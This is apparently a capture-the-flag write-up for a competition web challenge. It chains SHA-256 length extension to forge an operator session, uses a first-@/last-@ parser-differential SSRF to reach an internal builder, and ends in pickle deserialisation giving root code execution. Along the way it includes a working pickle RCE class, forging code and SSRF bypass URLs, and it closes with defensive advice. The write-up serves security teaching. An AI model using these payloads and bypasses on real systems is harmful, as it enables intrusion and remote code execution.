# Cold Feet — a broken MAC, a parser-differential SSRF, and pickle RCE

| | |
|---|---|
| **Competition** | ADF CSA Cyber Skills Challenge 2026 (CSC) |
| **Mission** | The Final Broadcast |
| **Category** | Web Exploitation (WX) |
| **Difficulty** | Expert · 340 pts |
| **Target** | `10.3.57.212:8080` — NordkapPortal/6.4 (builder `release-control` 4.1.7) |
| **Flag** | `FLAG{a3f9c1e07d4b26885f0ac1de93427b61}` |

**Print edition:** [`pdf/cold-feet.pdf`](../pdf/cold-feet.pdf)


## TL;DR

Nordkap's provisioning portal hands every visitor an anonymous "session capability" of the form
`payload.seal`, where the seal is a 64-hex SHA-256 MAC over the payload keyed with a 32-byte shared
key used as a **prefix**, not as an HMAC key — so the seal is length-extendable. Appending
`&tier=operator` (plus the mandatory SHA-256 padding) turns a guest capability into an operator one,
provided the padding bytes reach the verifier intact, which the query-string presentation allows but
the header presentation does not. The operator console then names the internal builder, an SSRF
allow-list is defeated by a parser differential (validator splits at the first `@`, the fetcher at
the last), and the builder unpickles a forged envelope as root, printing the protected release value.

## The brief

> Refrigerated sea freight runs on telemetry, and Nordkap Freight Telemetry sells the platform that
> provisions tracking units for refrigerated sea freight containers. Korivo, the AI that picks The
> Broadcaster's targets, has had months to choose where those units go, and with the final broadcast
> counting down the taskforce has traced a protected release value into the provisioning stack behind
> Nordkap's operator portal. The portal is reachable at http://{target-ip}:8080 and serves its HTTP
> API under /api/v1; start from the anonymous session the portal issues on first contact. The
> protected release value is held by an internal builder that has no address of its own, so it must
> be approached through the portal.

**Flag format:** `FLAG{32_lowercase_hex_characters}` · **Skills:** Web Exploitation (WX)

## What we were looking at

| Item | Detail |
|---|---|
| Target | `http://10.3.57.212:8080` |
| Service | NordkapPortal/6.4 (portal 6.4.2); internal builder `release-control` 4.1.7 |
| Supplied artefacts | none |
| Credentials | none — an anonymous session capability is issued on first contact |

The brief's key phrase — "an internal builder that has no address of its own" — meant the builder is
only reachable on the portal's Docker network, so the portal itself must become the proxy. The
realistic chain was therefore capability forgery → SSRF → builder, and the only genuinely hard part
was the capability. The portal also speaks a self-describing capability format over HTTP, which is
unusual — most services do not advertise their own MAC key length, and the ones that do are usually
teaching you exactly how to break them.

## Attack chain at a glance

```text
 [1] GET /api/v1/session            guest capability: payload + seal
      │  seal = sha256(key ‖ payload), key advertised as seal_key_bytes: 32
      ▼
 [2] Length extension               append "&tier=operator"
      │  must travel as a QUERY PARAMETER (?session=…) — the header path hashes ASCII literally
      ▼
 [3] Operator console               /api/v1/console?session=<forged>
      │  names release-control:9000 /ingest as the hidden pipeline
      ▼
 [4] SSRF parser differential       the allow-list reads the authority before the FIRST "@",
      │  urllib resolves userinfo at the LAST "@"  →  the host fetched is release-control:9000
      │  (the payload rides in the import body, so its separators never reach a query string)
      ▼
 [5] Builder verifies the same prefix MAC, then pickle.loads the base64 stream
      │  __reduce__ → eval → root
      └─▶ /opt/control/private/objective.txt
          FLAG{a3f9c1e07d4b26885f0ac1de93427b61}
```

## Reconnaissance

1. Enumerate the surface.

```bash
$ curl -s http://10.3.57.212:8080/            # route index
$ nmap -Pn -n -p- --open --min-rate 2000 10.3.57.212   # only 8080/tcp
$ ffuf -u http://10.3.57.212:8080/FUZZ -w .../common.txt -mc 200,403   # -> healthz only
```

**Read:** published routes `/api/v1/session`, `/api/v1/console`, `/api/v1/console/manifest/import`,
`/api/v1/manifest/sources`, `/api/v1/fleet` (plus an undeclared `/healthz`).

2. Read the session capability — the endpoint volunteers its own layout:

```json
{
  "layout": "payload fields, then '.', then the 64 character provisioning seal",
  "payload": "tier=guest&scope=portal.session&sid=NK-PORTAL-GUEST-0001&workspace=fleet-provisioning&region=eu-north&issued=2026-01-15T08:00:00Z&expires=2027-01-15T08:00:00Z",
  "payload_bytes": 158,
  "presentation": "X-Nordkap-Session",
  "seal": "0618ebe74fae494e4035f8d22a390ec3251293be745f558f0a59091b0ca8a17e",
  "seal_key_bytes": 32,
  "seal_key_material": "shared provisioning key, 32 bytes",
  "seal_width": 64
}
```

**Read:** a designer who volunteers the key length (32) and the exact payload length is telling you
the MAC is prefix-keyed — the only reason key length matters to an attacker.

3. Confirm the authorisation boundary with the guest capability.

```bash
$ curl -s -H "X-Nordkap-Session: <token>" http://10.3.57.212:8080/api/v1/console
{"error": "console access needs the operator tier", "tier": "guest"}
```

**Read:** the error text is a clean three-stage oracle — `session capability not recognised`
(structure), `session capability seal not recognised` (MAC), and `console access needs the operator
tier` (MAC valid, authorisation failed).

## The investigation

### Hypothesis 1 — the seal is `sha256(key ‖ payload)`, not HMAC

`seal_key_bytes: 32` is stated outright, and the seal is 64 hex characters. Probing showed the MAC
covers the payload byte-for-byte (reordering, truncating, or adding any field breaks it), and that
it is **not** HMAC, because a SHA-256 length extension from the known `(payload, seal)` pair verifies
for a sweep of prefix lengths — and the only length that works is **32**, the key length.

### Hypothesis 2 — the transport, not the crypto, is what will bite

The first extension attempts failed for a non-crypto reason: sent in the `X-Nordkap-Session` header,
the server hashes the literal string, so the padding `%80%00…` is hashed as ASCII characters. The
same token sent as a query parameter works — the app unquotes the bytes before hashing, so `%80`
really is `0x80` at hash time. A MAC oracle that disagrees with itself was a cue to enumerate
presentation paths before re-deriving maths.

### Hypothesis 3 — the SSRF allow-list is parsed differently from the fetcher

`POST /api/v1/console/manifest/import {"url": ...}` is restricted to
`manifest.nordkap-fleet.example`. The validator inspects the authority **before the first `@`**, while
`urllib`/`http.client` resolve userinfo at the **last `@`**. That differential is the bypass.

### Hypothesis 4 — the builder unpickles the staged stream

The builder documents its envelope: origin block, then `.`, then base64 staged stream, then the
64-character seal (the same key the console capability carries). It verifies the seal with the same
prefix MAC, then `pickle.loads(base64.b64decode(stream))` as root.

### Hypothesis 5 — the builder hop re-uses the same broken MAC

The builder's documentation names its own weakness: the envelope is `origin . base64(pickle) . seal`,
the seal is "the same … the console session capability carries", and the middle part is a base64
"staged" stream. Same key, same prefix MAC, and a stream that must be deserialised — the first
benign pickle came back as `"result": "staged"` with the object echoed, confirming `pickle.loads`,
not JSON. Because the MAC is the same prefix construction, the already-forged extension can be
re-used: the origin block simply becomes `payload ‖ pad₁` and the tag covers
`payload ‖ pad₁ ‖ "." ‖ b64`. The only genuinely new wrinkle is the decode layer on the builder hop,
which is the last obstacle below.

## What didn't work

| Attempt | Result | What it ruled out |
|---|---|---|
| Sending the forged token in `X-Nordkap-Session` | `seal not recognised` every time | the header hashes the literal ASCII string, so `%80` padding is mangled |
| SSRF prefix/suffix variants (`…example.evil@…`) | rejected | the check is an equality test on its own naive parse, not a substring match |
| First RCE pickle | `'latin-1' codec can't encode character '\ufffd' in position 158` | the builder decodes URLs as UTF-8-with-replacement, then latin-1-encodes for hashing |

The pattern: none of these failures were in the primitives themselves — the crypto, the MAC, the
allow-list and the pickle all did their job in isolation. The bugs lived in the seams between
decoders, which is the entire shape of this challenge.

## The breakthrough

Three encoding/presentation mismatches stacked on one broken MAC. The seal is `sha256(key ‖
payload)` (length-extendable); the header-vs-query hashing asymmetry decides whether the padding
survives; and the validator-vs-fetcher authority split (first `@` vs last `@`) plus the UTF-8-vs-
latin-1 padding encoding decides whether the forged envelope reaches `pickle.loads`. Each primitive
was sound alone; the exploit is the glue. What made this tractable rather than a maze was that each layer announced
its own contract — the session endpoint printed its key length, the console printed the builder
address, and the builder printed its own envelope format.

## Exploitation

### Stage 1 — forge the operator capability

```python
# payload P (158 bytes) and seal S from GET /api/v1/session
tag, pad1 = length_extend(S, 32 + len(P), b"&tier=operator")   # L = 32 == seal_key_bytes
forged = P + pad1 + "&tier=operator" + "." + tag
# present as a QUERY PARAMETER so the padding bytes survive:
#   GET /api/v1/console?session=<percent-encoded forged>
```

```text
$ curl -s "http://10.3.57.212:8080/api/v1/console?session=<urlencoded forged token>"
{
  "operator": {"scope": "portal.session", "tier": "operator"},
  "pipeline": {
    "builder": "release-control",
    "builder_address": "release-control:9000",
    "builder_endpoint": "/ingest",
    "note": "operator tools hand assembled releases straight to the builder over provisioning-net"
  },
  ...
}
```

### Stage 2 — SSRF into the builder

```text
POST /api/v1/console/manifest/import?session=<forged>
{"url": "http://manife...le\\@release-control:9000/ingest"}
```

Returns the builder's own documentation (service `NORDKAP-RELEASE-CONTROL`, build 4.1.7,
`submission.path = /ingest`).

### Stage 3 — pickle RCE → protected release value

Envelope = `origin "." base64(pickle) "." seal`, with `origin = P ‖ pad₁` and the seal extending the
console pair over `"." + b64`:

```python
class RCE:
    def __reduce__(self):
        return (eval, ("__import__('subprocess').check_output(['sh','-c',CMD],stderr=-2).decode()",))

b64 = base64.b64encode(pickle.dumps(RCE(), 2)).decode()
tag, pad1 = length_extend(S, 32 + len(P), ("." + b64).encode())
manifest = P + pad1.decode("latin-1") + "." + b64 + "." + tag
# percent-encode: ASCII as-is, padding bytes as UTF-8 (%C2%80 / %00)
# GET http://…\@release-control:9000/ingest?manifest=<encoded manifest>
```

```text
$ id
uid=0(root) gid=0(root) groups=0(root)
$ ls -la /opt/control/private
-rw------- 1 root root 38 objective.txt
$ cat /opt/control/private/objective.txt
FLAG{a3f9c1e07d4b26885f0ac1de93427b61}
```

## Capturing the flag

```text
FLAG{a3f9c1e07d4b26885f0ac1de93427b61}
```

Validation: the value is the content of the builder's root-only `/opt/control/private/objective.txt`
("protected release value"), exactly 32 lowercase hex characters as the brief demanded, and was
printed only after the forged envelope's seal verified and the pickle executed as `uid=0`.

## How we solved it — reasoning

1. **The brief named the shape.** "No address of its own" meant the builder is Docker-network-only,
   so the portal had to proxy. The chain was fixed — forgery → SSRF → builder — and only the
   capability was unknown.
2. **The session endpoint is self-describing.** `seal_key_bytes: 32`, `seal_width: 64`, exact payload
   length — a designer telling you the key length is telling you the MAC is prefix-keyed. A
   length-extension sweep over prefix lengths 0..259 confirmed 32.
3. **The first failures were transport, not crypto.** Header presentation hashes ASCII; query
   presentation decodes bytes. Enumerating presentation paths before re-deriving maths was the habit
   that paid off.
4. **The SSRF differential was confirmed empirically.** `\@` and `%2F@` variants of the approved
   name were accepted *and* fetched; `…example.evil@…` was rejected — checker splits at first `@`,
   client at last `@`.
5. **The builder's own docs named its weakness.** Same key, same prefix MAC, and a base64 "staged"
   stream — the first benign pickle came back `"result": "staged"`, confirming `pickle.loads`, not
   JSON.
6. **The last obstacle was encoding again.** Padding sent as `%80` becomes U+FFFD under
   UTF-8-with-replacement; encoding it as `%C2%80` makes U+0080, which latin-1 collapses back to the
   single byte `0x80`.

Worth stating plainly: this challenge is three encoding/presentation mismatches stacked on top of one
broken MAC — header vs query hashing, validator vs fetcher authority parsing, and UTF-8 vs latin-1
padding. In every case the cryptographic or validation primitive was sound in isolation; the bugs
lived in the seams between decoders. The habit that carried us through was treating every "it
should work but doesn't" as an encoding question first and a logic question second.

## Traps and gotchas

- **Send the forged token as `?session=…`, never as `X-Nordkap-Session`** — the header path hashes
  ASCII and mangles the padding.
- **The SSRF allow-list is first-`@` vs last-`@`** — `\@` and `%2F@` forms are the ones that pass;
  plain prefix/suffix tricks are rejected.
- **Encode padding as UTF-8 codepoints (`%C2%80`, `%00`)** for the builder hop, or the latin-1
  re-encode turns `%80` into a replacement character and the seal breaks.
- **The error oracle has three distinct stages** — read them: structure, MAC, authorisation.

## Defending against this

- Use `hash_hmac('sha256', payload, key)` instead of a prefix MAC, and a canonical, unambiguous
  encoding for the signed string.
- Hash the same bytes regardless of presentation channel — decode query and header uniformly before
  verification.
- Validate SSRF host allow-lists with the same URL parser the fetcher uses (last-`@` authority), or
  resolve and compare hostnames, not raw strings.
- Never `pickle.loads` untrusted data; use a safe serializer, and keep the builder's deserialiser
  unprivileged and network-segmented from the portal.
- Verify signatures over a single canonical byte stream regardless of how the value was transported,
  so the header and query presentations cannot disagree about what was signed.

## Appendix — forge/exploit excerpts

```python
# length extension (prefix MAC)
tag, pad1 = length_extend(S, 32 + len(P), b"&tier=operator")
# SSRF payloads that pass the allow-list
"http://manife...ple\\@release-control:9000/ingest"
"http://manife...e%2F@release-control:9000/ingest"
# pickle RCE envelope
manifest = P + pad1.decode("latin-1") + "." + b64 + "." + tag
```

## Tags

`broken-mac`, `length-extension`, `sha256`, `session-forgery`, `ssrf`, `allowlist-bypass`, `parser-differential`, `pickle-deserialisation`, `rce`, `docker`

---

*Evidence provenance: this write-up reconstructs the engagement on the original CSC lab instance
(10.3.57.212), which expired at the end of the event; transcripts are the ones captured during the
solve. The challenge has since been re-published on the ADFCSA 2026 Write-Ups board.*
